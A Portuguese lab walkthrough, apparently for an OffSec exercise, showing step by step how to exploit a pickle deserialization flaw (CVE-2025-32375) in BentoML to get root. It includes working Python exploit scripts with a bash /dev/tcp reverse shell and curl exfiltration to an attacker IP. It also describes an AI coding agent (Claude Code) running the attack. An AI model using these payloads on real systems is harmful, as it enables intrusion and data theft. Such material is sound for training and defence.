---
tags: [offsec, lab, rce, pickle, deserialization, python, bentoml, cve-2025-32375, root]
alvo: 192.168.200.234
servico: BentoML Execution Server (Uvicorn)
cve: CVE-2025-32375
nivel: Intermediário
status: Concluído — root + proof.txt capturado
---

# Walkthrough — BentoML CVE-2025-32375 Pickle RCE (192.168.200.234)

> **Leitura estimada:** 30–40 min  
> **Público-alvo:** iniciantes em segurança ofensiva que nunca ouviram falar de desserialização ou pickle

📂 **Exploit/payload e wordlists criados nesta exploração** estão em [`Artefatos/`](Artefatos/) (`exploit_CVE-2025-32375.py`, `exfil_cmd.py`).

---

## Índice

1. [Como Pensar — O Mapa Mental Antes de Qualquer Comando](#1-como-pensar--o-mapa-mental-antes-de-qualquer-comando)
2. [Pré-requisitos](#2-pré-requisitos)
3. [Fase 0 — Descobrir o IP do Atacante](#3-fase-0--descobrir-o-ip-do-atacante)
4. [Fase 1 — Reconhecimento de Portas](#4-fase-1--reconhecimento-de-portas)
5. [Fase 2 — Enumeração Web e Identificação do Alvo](#5-fase-2--enumeração-web-e-identificação-do-alvo)
6. [Conceito Fundamental — O que é Pickle e Por Que é Perigoso](#6-conceito-fundamental--o-que-é-pickle-e-por-que-é-perigoso)
7. [Fase 3 — Pesquisa do Exploit no GitHub](#7-fase-3--pesquisa-do-exploit-no-github)
8. [Fase 4 — Tentativa 1: Reverse Shell via Netcat (e Por Que Falhou)](#8-fase-4--tentativa-1-reverse-shell-via-netcat-e-por-que-falhou)
9. [Fase 5 — Tentativa 2: Exfiltração via Curl (Abordagem que Funcionou)](#9-fase-5--tentativa-2-exfiltração-via-curl-abordagem-que-funcionou)
10. [Fase 6 — Localizar e Ler a Flag](#10-fase-6--localizar-e-ler-a-flag)
11. [Fase 7 — Persistência via SSH (Troca de Senha)](#11-fase-7--persistência-via-ssh-troca-de-senha)
12. [Causa-Raiz e Correção](#12-causa-raiz-e-correção)
13. [Cadeia de Exploração Resumida](#13-cadeia-de-exploração-resumida)
14. [Checklist — O que Sempre Observar em Alvos com Frameworks ML](#14-checklist--o-que-sempre-observar-em-alvos-com-frameworks-ml)
15. [Glossário](#15-glossário)

---

## 1. Como Pensar — O Mapa Mental Antes de Qualquer Comando

Antes de ver qualquer comando, veja o mapa completo do raciocínio. Isso evita que você se perca nos detalhes e esqueça o objetivo maior.

```
[Alvo: 192.168.200.234]
        │
        ▼
  Scan de portas ──► Porta 3000 (Uvicorn/HTTP POST only)
        │             Porta 8888 (BentoML Swagger UI)
        │             Porta 22  (SSH)
        │
        ▼
  Identificar serviço ──► BentoML (framework ML em Python)
        │                  Uvicorn (servidor ASGI)
        │
        ▼
  Qual versão? ──► Swagger UI + headers HTTP ──► BentoML < 1.4.8
        │
        ▼
  Pesquisar CVE ──► CVE-2025-32375
        │           "pickle.loads() sem validação no execution server"
        │
        ▼
  Construir payload ──► Objeto Python com __reduce__
        │               que chama os.system() ao ser desserializado
        │
        ▼
  Enviar via POST ──► porta 3000 com headers especiais
  Content-Type: application/vnd.bentoml.pickled
        │
        ▼
  Execução como root ──► BentoML roda como root no container
        │
        ▼
  Exfiltrar dados ──► curl do alvo → nc listener no atacante
        │
        ▼
  Trocar senha root ──► echo 'root:senha' | chpasswd
        │
        ▼
  SSH como root ──► sshpass + ssh ──► acesso total
```

**Lição principal:** a porta 3000 só aceita POST e não tem autenticação. Isso por si só é suspeito. Um servidor que aceita dados sem autenticar o remetente é candidato a vulnerabilidade de entrada não validada.

---

## 2. Pré-requisitos

### Ferramentas necessárias

| Ferramenta | Versão mínima | Para que serve neste lab | Como verificar |
|---|---|---|---|
| `nmap` | qualquer | Descoberta de portas e versões | `nmap --version` |
| `curl` | qualquer | Requisições HTTP manuais | `curl --version` |
| `python3` | 3.8+ | Construir e enviar o exploit pickle | `python3 --version` |
| `pip3` / `requests` | qualquer | Biblioteca HTTP para o exploit | `pip3 show requests` |
| `nc` (netcat) | qualquer | Listener para receber conexões | `nc --version` ou `which nc` |
| `sshpass` | qualquer | SSH com senha em argumento | `which sshpass` |
| `lsof` | qualquer | Verificar processo usando porta | `which lsof` |

### Instalar dependência do exploit se necessário

```bash
pip3 install requests -q
```

| Parte | O que faz | Por que aqui |
|---|---|---|
| `pip3` | Gerenciador de pacotes Python 3 | Garante que instala para Python 3, não Python 2 |
| `install requests` | Instala a biblioteca `requests` | O exploit usa `requests.post()` para enviar o pickle |
| `-q` | Modo silencioso (quiet) | Suprime a saída verbosa de progresso |

### Endereços desta sessão

| Variável | Valor nesta sessão | Como descobrir o seu |
|---|---|---|
| IP do atacante (tun0) | `192.168.45.240` | `ip addr show tun0` — ver Fase 0 |
| IP do alvo | `192.168.200.234` | Fornecido pelo laboratório |
| Porta de callback (nc) | `8000` | Escolha livre — qualquer porta não usada |

> ⚠️ **Atenção:** o IP do atacante (`192.168.45.240`) vai aparecer em todos os payloads. Você deve substituí-lo pelo IP real da sua interface `tun0` ao reproduzir este writeup.

---

## 3. Fase 0 — Descobrir o IP do Atacante

**Objetivo:** saber qual IP o alvo vai ver como origem das requisições. Em labs com VPN (Hack The Box, OffSec), o IP de atacante é o da interface `tun0`, não do `eth0` (que é a rede local da sua máquina física).

### 🖥️ Na interface (jeito simples)
Abra um terminal no Kali e execute:

```bash
ip addr show tun0 | grep "inet "
```

### 🤖 Como eu fiz (headless)

```bash
ip addr show tun0 | grep "inet " | awk '{print $2}' | cut -d/ -f1
```

**Saída obtida:**
```
192.168.45.240
```

**Tabela de parâmetros:**

| Parâmetro/Operador | O que faz | Por que usamos aqui |
|---|---|---|
| `ip addr show tun0` | Mostra informações da interface de rede `tun0` | `tun0` é a interface criada pela VPN do lab — é o IP que o alvo vai ver |
| `\|` (pipe) | Pega a saída do comando à esquerda e entrega como entrada para o comando à direita | Encadeia os comandos sem arquivo intermediário |
| `grep "inet "` | Filtra apenas a linha com endereço IPv4 (contém a string "inet ") | Remove linhas de endereço IPv6 e outros dados |
| `awk '{print $2}'` | Imprime o segundo campo da linha (separado por espaço) | O segundo campo é `192.168.45.240/24` |
| `cut -d/ -f1` | Corta o texto usando `/` como delimitador e pega o primeiro campo | Remove a máscara de rede `/24`, deixando só o IP |

**O que observar:** o IP termina em `/24` antes do `cut` — essa é a notação CIDR. O que importa é só o IP antes da barra.

**Por quê:** todo payload que dispara uma conexão de volta para o atacante (reverse shell, curl de exfiltração) precisa usar esse endereço. Se usar o IP errado, o alvo vai tentar se conectar em lugar nenhum e o ataque falha silenciosamente.

---

## 4. Fase 1 — Reconhecimento de Portas

O reconhecimento é sempre feito em duas etapas: primeiro uma varredura rápida de todas as portas para descobrir quais estão abertas, depois um scan detalhado apenas nas portas descobertas. Essa divisão economiza tempo — o scan detalhado com scripts é lento; rodar ele em 65535 portas seria demorado demais.

### Etapa 1.1 — Varredura rápida de todas as portas

**Objetivo:** descobrir rapidamente quais das 65535 portas TCP estão abertas no alvo, sem gastar tempo com detecção de versão ou scripts.

#### 🖥️ Na interface / 🤖 Como eu fiz (mesmo comando)

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.200.234
```

**Saída obtida:**
```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-07-21 19:58 -0400
Nmap scan report for 192.168.200.234
Host is up (0.15s latency).
Not shown: 65532 closed tcp ports (reset)
PORT     STATE SERVICE
22/tcp   open  ssh
3000/tcp open  ppp
8888/tcp open  sun-answerbook

Nmap done: 1 IP address (1 host up) scanned in 14.79 seconds
```

**Tabela de parâmetros:**

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-p-` | Escaneia todas as 65535 portas TCP | Sem isso, o nmap só verifica as ~1000 mais comuns e poderia perder o BentoML na 3000 ou 8888 |
| `--open` | Mostra apenas portas com estado "open" (abertas) | Filtra ruído — portas fechadas e filtradas não interessam neste momento |
| `-T5` | Velocidade de varredura máxima (escala de 1 a 5) | Labs aceitam velocidade alta; em alvos reais, T3 ou T4 são mais seguros |
| `--min-rate=5000` | Envia no mínimo 5000 pacotes por segundo | Complementa o T5 para forçar velocidade máxima |
| `-Pn` | Não faz ping antes de varrer (trata o host como ativo) | Muitos firewalls bloqueiam ICMP; sem isso, o nmap abandona o host se o ping falha |
| `-n` | Não resolve nomes DNS | Evita latência de DNS; em labs não precisamos de nomes |
| `192.168.200.234` | Endereço IP do alvo | Fornecido pelo laboratório — valor real usado nesta sessão |

**O que observar na saída:**
- Três portas abertas: **22, 3000, 8888**
- O nmap chutou os nomes de serviço (`ppp`, `sun-answerbook`) errado — esses nomes são de portas históricas. O que importa é confirmar o serviço real na próxima etapa

**Por quê fazemos a etapa 1 separada:** se rodássemos `nmap -sC -sV -p-` direto (tudo junto), a varredura com scripts em 65535 portas levaria vários minutos. Separando, a etapa 1 leva ~15 segundos e já nos diz onde focar.

---

### Etapa 1.2 — Scan detalhado nas portas descobertas

**Objetivo:** descobrir versões exatas dos serviços e coletar informações de scripts NSE (scripts de detecção automática do nmap) nas três portas encontradas: 22, 3000 e 8888.

#### 🖥️ Na interface / 🤖 Como eu fiz (mesmo comando)

```bash
nmap -p22,3000,8888 -sC -sV -oN /tmp/nmap_192.168.200.234.txt 192.168.200.234
```

**Saída obtida:**
```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-07-21 19:58 -0400
Nmap scan report for 192.168.200.234
Host is up (0.15s latency).

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.12 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 6d:9d:97:5e:77:2d:c0:48:3a:0f:47:0b:dc:18:95:2d (RSA)
|   256 78:53:85:ac:47:0f:6d:4a:92:03:1e:60:08:e0:78:b3 (ECDSA)
|_  256 cc:95:0e:40:8e:62:bd:d9:36:ad:ad:3a:96:cf:1b:dd (ED25519)
3000/tcp open  http    Uvicorn
|_http-server-header: uvicorn
|_http-title: Site doesn't have a title (text/plain; charset=utf-8).
8888/tcp open  http    Uvicorn
|_http-server-header: uvicorn
|_http-title: BentoML Prediction Service
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**Tabela de parâmetros:**

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-p22,3000,8888` | Especifica exatamente as portas a varrer | Usamos os valores reais da etapa 1 — sem variáveis, sem risco de erro |
| `-sC` | Executa scripts NSE padrão (default scripts) | Coleta informações extras: título HTTP, certificados, hostnames, etc. |
| `-sV` | Detecta versão dos serviços | Retorna "Uvicorn" em vez de "http genérico" — informação essencial para buscar CVEs |
| `-oN /tmp/nmap_192.168.200.234.txt` | Salva a saída em formato texto legível no arquivo indicado | Permite consultar os resultados depois sem repetir o scan |
| `192.168.200.234` | IP do alvo | Valor real desta sessão |

**O que observar e por quê é importante:**

| Campo da saída | Valor | O que isso implica |
|---|---|---|
| `http-title: BentoML Prediction Service` (porta 8888) | BentoML está rodando | Identificamos o framework — agora buscamos CVEs de BentoML |
| `http-server-header: uvicorn` | Servidor ASGI Python | BentoML usa Uvicorn como servidor web — framework Python |
| `http-title: Site doesn't have a title` (porta 3000) | Resposta mínima — provavelmente API | Sem título HTML sugere que não é uma interface web convencional |
| `OpenSSH 8.2p1 Ubuntu` | SSH disponível | Se conseguirmos credenciais, podemos entrar via SSH (importante para persistência) |

**Decisão tomada com base nessa saída:** o BentoML na porta 8888 tem interface Swagger (UI de documentação de API). A porta 3000 também roda Uvicorn mas sem título — provavelmente é o "execution server" interno do BentoML. Próximo passo: acessar ambas via HTTP para entender a superfície de ataque.

---

## 5. Fase 2 — Enumeração Web e Identificação do Alvo

### 5.1 — Checar cabeçalhos HTTP e comportamento das portas

**Objetivo:** identificar como cada porta se comporta (o que aceita, o que retorna) e coletar pistas sobre versão e funcionalidade antes de qualquer ferramenta mais pesada.

#### 🖥️ Na interface (jeito simples)
Abra o Firefox e acesse:
- `http://192.168.200.234:8888` — deve aparecer a Swagger UI do BentoML
- `http://192.168.200.234:3000` — deve aparecer "Method Not Allowed"

#### 🤖 Como eu fiz (headless)

```bash
curl -sI http://192.168.200.234:8888
```

**Saída obtida (porta 8888):**
```
HTTP/1.1 200 OK
date: Tue, 21 Jul 2026 23:58:53 GMT
server: uvicorn
content-length: 2945
content-type: text/html; charset=utf-8
```

```bash
curl -sI http://192.168.200.234:3000
```

**Saída obtida (porta 3000):**
```
HTTP/1.1 405 Method Not Allowed
date: Tue, 21 Jul 2026 23:58:54 GMT
server: uvicorn
allow: POST
content-length: 18
content-type: text/plain; charset=utf-8
```

**Tabela de parâmetros (curl):**

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-s` | Modo silencioso (silent) — remove barra de progresso | A barra de progresso polui a saída quando estamos capturando texto |
| `-I` | Faz uma requisição HTTP HEAD (só baixa cabeçalhos, não o corpo) | Cabeçalhos revelam servidor, tipo de conteúdo e comportamento sem baixar a página inteira |

**O que observar — o detalhe mais importante:**

A porta 3000 retornou:
```
HTTP/1.1 405 Method Not Allowed
allow: POST
```

O cabeçalho `allow: POST` revela que essa rota só aceita requisições POST. Um endpoint HTTP que:
- Não tem autenticação (não retornou 401)
- Só aceita POST (provavelmente espera um corpo com dados)
- Não tem interface web (sem HTML)

...é quase certamente uma API que processa dados enviados pelo cliente. Isso é exatamente o tipo de endpoint onde vulnerabilidades de desserialização aparecem.

---

### 5.2 — Checar a documentação da API (OpenAPI/Swagger)

**Objetivo:** descobrir quais endpoints existem e entender a estrutura da API sem precisar de feroxbuster — o BentoML expõe automaticamente um `/docs.json` com toda a documentação.

> **Nota:** o conhecimento de que BentoML expõe `/docs.json` vem da documentação oficial do framework. Para qualquer CMS/framework desconhecido, a primeira tentativa seria `feroxbuster` ou verificar a documentação oficial do produto identificado.

**Referência:** https://docs.bentoml.com/en/latest/reference/api_io_descriptors.html

#### 🤖 Como eu fiz (headless)

```bash
curl -s http://192.168.200.234:8888/docs.json | python3 -c "import sys,json; d=json.load(sys.stdin); print('Version:', d.get('info',{}).get('version','N/A')); print('Title:', d.get('info',{}).get('title','N/A')); [print(m.upper(), p) for p,methods in d.get('paths',{}).items() for m in methods]"
```

#### 🖥️ Na interface (jeito simples)
Abra o Firefox e acesse `http://192.168.200.234:8888` — a Swagger UI mostra todos os endpoints visualmente.

**Saída obtida:**
```
Version: None
Title: myservice
GET /healthz
GET /livez
GET /readyz
GET /metrics
```

**O que observar:** a versão não aparece no `/docs.json`. Isso é esperado — o BentoML expõe a versão do serviço, não do próprio framework. Precisamos de outro jeito de confirmar a versão.

**Tabela de parâmetros do comando:**

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `curl -s http://192.168.200.234:8888/docs.json` | Baixa o JSON de documentação da API | Endpoint padrão do BentoML com toda a estrutura da API |
| `\|` | Passa a saída para o próximo comando | Encadeia o curl com o Python sem arquivo intermediário |
| `python3 -c "..."` | Executa um script Python passado como argumento | Parseia o JSON na linha de comando sem criar arquivo |
| `import sys,json` | Importa bibliotecas padrão | `sys` para ler stdin, `json` para parsear |
| `json.load(sys.stdin)` | Lê o JSON vindo do pipe (saída do curl) | stdin é de onde vêm os dados quando o comando recebe um pipe |
| `d.get('paths',{}).items()` | Pega todos os caminhos da API | `paths` é a chave OpenAPI com os endpoints |

---

### 5.3 — Confirmar a versão do BentoML via métricas Prometheus

**Objetivo:** o endpoint `/metrics` expõe métricas do Prometheus com informações sobre o serviço — incluindo o nome do serviço e às vezes a versão.

#### 🤖 Como eu fiz

```bash
curl -s http://192.168.200.234:8888/metrics | grep -i "bentoml" | grep -v "request_in_progress\|request_total\|request_duration" | head -20
```

**Saída obtida:** nenhuma saída relevante — as métricas mostravam `service_version="not available"`.

**Decisão:** a versão não está diretamente exposta nas métricas. Mas o nmap já identificou "BentoML Prediction Service" e o título da Swagger UI confirma BentoML. A versão será confirmada pela pesquisa do CVE e pelo comportamento do exploit.

---

## 6. Conceito Fundamental — O que é Pickle e Por Que é Perigoso

Antes de construir o exploit, é essencial entender o mecanismo da vulnerabilidade. Sem entender isso, você não vai conseguir adaptar o exploit para outros contextos.

### O que é serialização?

**Analogia:** imagine que você tem um objeto físico complexo — uma mochila cheia de coisas, com bolsos externos e internos. Para mandar por correio, você precisa desmontá-la, colocar em uma caixa (serializar) e enviar. Do outro lado, alguém monta a mochila de volta (desserializar).

Em Python, **serialização** é converter um objeto Python (uma lista, um dicionário, uma instância de classe) em uma sequência de bytes que pode ser armazenada ou transmitida. **Desserialização** é o processo inverso: receber esses bytes e reconstruir o objeto.

### O que é o módulo `pickle`?

`pickle` é a biblioteca padrão do Python para serialização. Ela converte qualquer objeto Python em bytes e vice-versa:

```python
import pickle

# Serializar (objeto → bytes)
minha_lista = [1, 2, 3]
bytes_serializados = pickle.dumps(minha_lista)
# resultado: b'\x80\x05\x95\x11\x00\x00\x00\x00\x00\x00\x00]\x94(K\x01K\x02K\x03e.'

# Desserializar (bytes → objeto)
lista_de_volta = pickle.loads(bytes_serializados)
# resultado: [1, 2, 3]
```

### Por que pickle é perigoso?

O `pickle` tem um mecanismo de extensão chamado `__reduce__`. Quando você serializa um objeto, o Python pergunta ao objeto "como você quer ser recriado?". Se o objeto definir um método `__reduce__`, o pickle vai chamá-lo para saber como serializar/desserializar.

O `__reduce__` deve retornar uma tupla: `(função_a_chamar, argumentos)`. Quando desserializa, o pickle simplesmente chama essa função com esses argumentos.

**O problema:** não há restrição sobre qual função o `__reduce__` pode retornar. Um objeto malicioso pode retornar qualquer função — inclusive `os.system()`:

```python
import pickle, os

class Payload:
    def __reduce__(self):
        return (os.system, ("id",))

bytes_maliciosos = pickle.dumps(Payload())
# Quando alguém fizer pickle.loads(bytes_maliciosos),
# Python vai chamar os.system("id") automaticamente
```

**O moment exato de execução:** o código é executado no instante em que `pickle.loads()` é chamado, não quando o objeto foi criado. Então o atacante cria o payload na sua máquina, envia pela rede, e o código malicioso roda na máquina do alvo.

### Como o CVE-2025-32375 funciona

O BentoML tem dois componentes que rodam separados:
1. **API Server** (porta 8888) — recebe requisições dos usuários e distribui para runners
2. **Execution Server / Runner** (porta 3000) — processa o trabalho real dos modelos ML

O execution server foi projetado para ser **interno** — só deveria receber conexões do API server na mesma máquina. Mas, por configuração incorreta, ele estava exposto publicamente na porta 3000.

O execution server aceita um cabeçalho especial `Content-Type: application/vnd.bentoml.pickled` e, ao receber esse tipo de requisição, chama `pickle.loads()` nos dados do corpo sem nenhuma validação. O código vulnerável no BentoML < 1.4.8 era essencialmente:

```python
# Código VULNERÁVEL (simplificado) — não execute
body = await request.body()
if request.headers.get("content-type") == "application/vnd.bentoml.pickled":
    payload = pickle.loads(body)  # ← PONTO VULNERÁVEL: sem validação
    result = runner.process(payload)
```

**Resultado:** qualquer pessoa que consiga enviar uma requisição POST para a porta 3000 com os cabeçalhos corretos pode executar código arbitrário no servidor.

---

## 7. Fase 3 — Pesquisa do Exploit no GitHub

**Objetivo:** encontrar um Proof of Concept (PoC) existente do CVE-2025-32375 para entender a estrutura exata dos cabeçalhos e adaptar para o nosso alvo.

**Por que GitHub antes do Exploit-DB:** CVEs de 2022 em diante frequentemente têm PoC só no GitHub — o Exploit-DB tem atraso de meses para incluir exploits novos. A pesquisa no GitHub retorna resultados em tempo real.

#### 🤖 Como eu fiz (via API pública — sem autenticação)

```bash
curl -s "https://api.github.com/search/repositories?q=CVE-2025-32375+bentoml&sort=stars&order=desc" | python3 -c "import sys,json; data=json.load(sys.stdin); [print(r['html_url'], r['stargazers_count'], 'stars', '-', r['description']) for r in data.get('items',[])[:10]]"
```

#### 🖥️ Na interface (jeito simples)
Abra o Firefox e acesse: `https://github.com/search?q=CVE-2025-32375&type=repositories&s=stars&o=desc`

**Saída obtida:**
```
https://github.com/theGEBIRGE/CVE-2025-32375 3 stars - This repository includes everything needed to run a PoC exploit for CVE-2025-32375 in a Docker environment. It runs the latest vulnerable version of BentoML (1.4.7).
```

**Tabela de parâmetros:**

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `https://api.github.com/search/repositories` | Endpoint da API do GitHub para busca de repositórios | API pública, sem autenticação, retorna JSON estruturado |
| `q=CVE-2025-32375+bentoml` | Termo de busca: CVE + nome do produto | `+` é espaço na URL; adicionar o nome do produto filtra falsos positivos |
| `sort=stars` | Ordena por número de estrelas | Repos mais estrelados tendem a ter exploits mais testados e documentados |
| `order=desc` | Ordem decrescente | Mais estrelas primeiro |
| `python3 -c "..."` | Parseia o JSON da resposta | Extrai URL, estrelas e descrição de cada repositório |
| `data.get('items',[])[:10]` | Pega até 10 resultados | Limita a saída para os mais relevantes |

**Lendo o exploit:**

```bash
curl -s "https://raw.githubusercontent.com/theGEBIRGE/CVE-2025-32375/main/exploit.py"
```

**Saída obtida — conteúdo completo do exploit do GitHub:**

```python
import requests
import pickle

url = "http://0.0.0.0:3000/"

headers = {
    "args-number": "1",
    "Content-Type": "application/vnd.bentoml.pickled",
    "Payload-Container": "NdarrayContainer",
    "Payload-Meta": '{"format": "default"}',
    "Batch-Size": "-1",
}


class P:
    def __reduce__(self):
        return (
            __import__("os").system,
            ('curl -X POST -d "$(id)" http://host.docker.internal:1337',),
        )


response = requests.post(url, headers=headers, data=pickle.dumps(P()))

print(response)
```

**O que aprender deste exploit:**

| Elemento | Valor | Por que é importante |
|---|---|---|
| `Content-Type: application/vnd.bentoml.pickled` | Cabeçalho especial | Sem ele, o servidor não trata o body como pickle |
| `args-number: 1` | Indica quantidade de argumentos | Necessário para o BentoML processar corretamente o pacote |
| `Payload-Container: NdarrayContainer` | Tipo de container esperado | BentoML usa esse tipo para arrays numpy — é o formato aceito pelo execution server |
| `Payload-Meta: {"format": "default"}` | Metadado do payload | Complementa o container type |
| `Batch-Size: -1` | Tamanho do batch | -1 indica processamento não-batch |
| `__import__("os").system` | Importa `os` e retorna a função `system` | A função que será chamada pelo pickle ao desserializar |
| `pickle.dumps(P())` | Serializa a instância de `P` | Gera os bytes que, ao serem desserializados, chamam `os.system()` |

---

## 8. Fase 4 — Tentativa 1: Reverse Shell via Netcat (e Por Que Falhou)

**Objetivo:** estabelecer uma sessão de shell interativo usando reverse shell. A ideia: o alvo se conecta de volta ao atacante, e o atacante recebe um terminal.

**Hipótese:** enviar um payload que chama `bash -i >& /dev/tcp/192.168.45.240/4455 0>&1` vai abrir um shell reverso que podemos usar interativamente.

### Como funciona um reverse shell

Normalmente, para se conectar a um servidor, o cliente inicia a conexão. Em um reverse shell, invertemos: o alvo (servidor) inicia a conexão de volta para o atacante (cliente). Isso é necessário porque o atacante geralmente não tem acesso direto ao servidor, mas o servidor tem acesso à internet.

```
Normal:  [Atacante] ──conecta──► [Alvo]
Reverse: [Atacante] ◄──conecta── [Alvo]
```

O bash redirecionado para TCP (`bash -i >& /dev/tcp/IP/PORTA 0>&1`) é uma forma de criar a conexão reversa usando apenas o bash, sem depender de ferramentas extras no alvo.

### Script do exploit com reverse shell

**Caminho:** `/tmp/exploit_CVE-2025-32375.py`  
**Criado em:** máquina do atacante (`192.168.45.240`)

Conteúdo completo do arquivo:

```python
import requests
import pickle

url = "http://192.168.200.234:3000/"

headers = {
    "args-number": "1",
    "Content-Type": "application/vnd.bentoml.pickled",
    "Payload-Container": "NdarrayContainer",
    "Payload-Meta": '{"format": "default"}',
    "Batch-Size": "-1",
}

LHOST = "192.168.45.240"
LPORT = 4455

class RCE:
    def __reduce__(self):
        cmd = f"bash -c 'bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1'"
        return (__import__("os").system, (cmd,))

print(f"[*] Enviando payload pickle para {url}")
print(f"[*] Reverse shell -> {LHOST}:{LPORT}")

response = requests.post(url, headers=headers, data=pickle.dumps(RCE()))
print(f"[*] Resposta HTTP: {response.status_code}")
```

**Explicação linha a linha das partes críticas:**

| Linha | O que faz |
|---|---|
| `class RCE:` | Define uma classe — só precisamos dela para ter o método `__reduce__` |
| `def __reduce__(self):` | Método especial que o pickle chama durante a serialização para saber como recriar o objeto |
| `cmd = f"bash -c '...'"` | Monta o comando de reverse shell como string — o `f` no início ativa f-string (interpolação de variáveis) |
| `bash -i` | Shell bash em modo interativo (`-i`) — necessário para ter um terminal funcional |
| `>&` | Redireciona stdout E stderr juntos para o destino |
| `/dev/tcp/192.168.45.240/4455` | No Linux/bash, `/dev/tcp/IP/PORTA` é um arquivo especial que abre uma conexão TCP para aquele IP e porta |
| `0>&1` | Redireciona stdin (entrada) para o mesmo lugar que stdout — ou seja, o que digitarmos no listener vai para o bash do alvo |
| `return (__import__("os").system, (cmd,))` | Diz ao pickle: "ao desserializar, chame `os.system(cmd)`" |
| `pickle.dumps(RCE())` | Serializa a instância de RCE — o `__reduce__` é chamado aqui para saber como serializar, mas o código `os.system` só roda quando o alvo desserializar |

### Passos executados

**Passo 1:** iniciar listener na porta 4455 (em background):

```bash
nc -lnvp 4455 > /tmp/shell_output.txt 2>&1 &
```

> ⚠️ **Aviso:** o `&` no final coloca o processo em background. A saída vai para `/tmp/shell_output.txt`, não para o terminal. Isso é necessário porque Claude Code não tem terminal interativo, mas você pode omitir `> /tmp/shell_output.txt 2>&1` e deixar o nc rodando em primeiro plano em outro terminal.

| Parâmetro | O que faz | Por que aqui |
|---|---|---|
| `nc` | Netcat — ferramenta de conexão TCP/UDP | Nosso listener que receberá a conexão do alvo |
| `-l` | Modo listen (escuta conexões entrantes) | Queremos receber, não iniciar |
| `-n` | Não resolve DNS | Velocidade, não precisamos de nomes |
| `-v` | Verbose — mostra conexões recebidas | Confirma quando o alvo se conectar |
| `-p 4455` | Porta que o nc vai escutar | Deve ser a mesma do payload; escolha livre (aqui: 4455) |
| `>` | Redireciona stdout para arquivo | Captura o output para ler depois |
| `/tmp/shell_output.txt` | Arquivo de destino | Caminho temporário para inspecionar o shell recebido |
| `2>&1` | Redireciona stderr (erros) para o mesmo lugar que stdout | Garante que mensagens de erro do nc também sejam capturadas |
| `&` | Executa em background | Libera o terminal para continuar rodando comandos |

**Passo 2:** executar o exploit:

```bash
python3 /tmp/exploit_CVE-2025-32375.py
```

**Passo 3:** verificar se recebemos conexão:

```bash
sleep 3 && cat /tmp/shell_output.txt
```

**Saída obtida:**
```
listening on [any] 4455 ...
connect to [192.168.45.240] from (UNKNOWN) [192.168.200.234] 47806
bash: cannot set terminal process group (961): Inappropriate ioctl for device
bash: no job control in this shell
root@bentoml:/usr/local/lib/python3.9/dist-packages/bentoml#
```

### O que aconteceu — e por que não funcionou como esperado

A conexão funcionou. Recebemos o shell — note `root@bentoml:...#` — mas há um problema: o netcat estava rodando em background com a saída redirecionada para um arquivo. Isso significa que:

1. A conexão TCP chegou ✅
2. O banner do shell está no arquivo ✅
3. Mas não há como enviar comandos de volta para o shell — stdin do nc está desconectado ❌

**Alternativa de execução que você faria na sua máquina (modo interativo):**

Se você rodar o listener em um terminal separado sem redirecionar para arquivo, o shell funciona completamente. O nc ficaria em foreground esperando a conexão e você digitaria comandos diretamente:

```bash
# Terminal 1 — listener interativo
nc -lnvp 4455

# Terminal 2 — disparo do exploit
python3 /tmp/exploit_CVE-2025-32375.py
```

Quando a conexão chegar no Terminal 1, você veria o prompt e poderia digitar comandos normalmente.

**Por que Claude Code não fez isso:** Claude Code não tem dois terminais interativos independentes. O workaround foi trocar a abordagem para exfiltração via HTTP, que não precisa de interação — o alvo envia os dados por conta própria.

---

## 9. Fase 5 — Tentativa 2: Exfiltração via Curl (Abordagem que Funcionou)

**Objetivo:** em vez de manter um shell interativo (que requer canal bidirecional), executar comandos no alvo e receber apenas a saída via HTTP. Isso é mais robusto quando o canal bidirecional é difícil de manter.

**A ideia:**
```
[Atacante: nc listener porta 8000]
        ↑
        │ (curl do alvo envia output via POST)
        │
[Alvo: executa comando → curl resultado → IP atacante:8000]
```

### Script de exfiltração

**Caminho:** `/tmp/exfil_cmd.py`  
**Criado em:** máquina do atacante (`192.168.45.240`)

Conteúdo completo:

```python
import requests
import pickle
import sys

url = "http://192.168.200.234:3000/"
headers = {
    "args-number": "1",
    "Content-Type": "application/vnd.bentoml.pickled",
    "Payload-Container": "NdarrayContainer",
    "Payload-Meta": '{"format": "default"}',
    "Batch-Size": "-1",
}

CMD = sys.argv[1] if len(sys.argv) > 1 else "id"

LHOST = "192.168.45.240"
LPORT = 8000

class RCE:
    def __reduce__(self):
        cmd = f"bash -c '{CMD} 2>&1 | curl -s -X POST http://{LHOST}:{LPORT} -d @-'"
        return (__import__("os").system, (cmd,))

print(f"[*] Executando: {CMD}")
r = requests.post(url, headers=headers, data=pickle.dumps(RCE()))
print(f"[*] Status: {r.status_code}")
```

**Explicação do comando composto executado no alvo:**

O payload que o alvo executa é:
```bash
bash -c 'id 2>&1 | curl -s -X POST http://192.168.45.240:8000 -d @-'
```

| Parte | O que faz | Interpretado por |
|---|---|---|
| `bash -c '...'` | Executa a string entre aspas como um shell bash | bash do alvo |
| `id` | Qualquer comando que queremos executar no alvo | bash do alvo |
| `2>&1` | Redireciona stderr (saída de erros) para stdout (saída normal) | bash do alvo |
| `\|` | Pega a saída do `id` e entrega para o `curl` | bash do alvo |
| `curl -s` | Cliente HTTP em modo silencioso | curl do alvo |
| `-X POST` | Faz uma requisição POST | curl do alvo |
| `http://192.168.45.240:8000` | Envia para o listener do atacante | curl do alvo |
| `-d @-` | O corpo do POST é lido do stdin (`-` = stdin, `@` = leia de) | curl do alvo |

> ⚠️ **Atenção:** todo este comando roda no alvo (`192.168.200.234`), não na máquina do atacante. É um **payload executado no alvo — não executar isoladamente no atacante**.

**Linha do Python mais importante:**
```python
CMD = sys.argv[1] if len(sys.argv) > 1 else "id"
```

| Parte | O que faz |
|---|---|
| `sys.argv` | Lista de argumentos passados ao script na linha de comando |
| `sys.argv[1]` | O primeiro argumento após o nome do script |
| `if len(sys.argv) > 1` | Verifica se pelo menos um argumento foi passado |
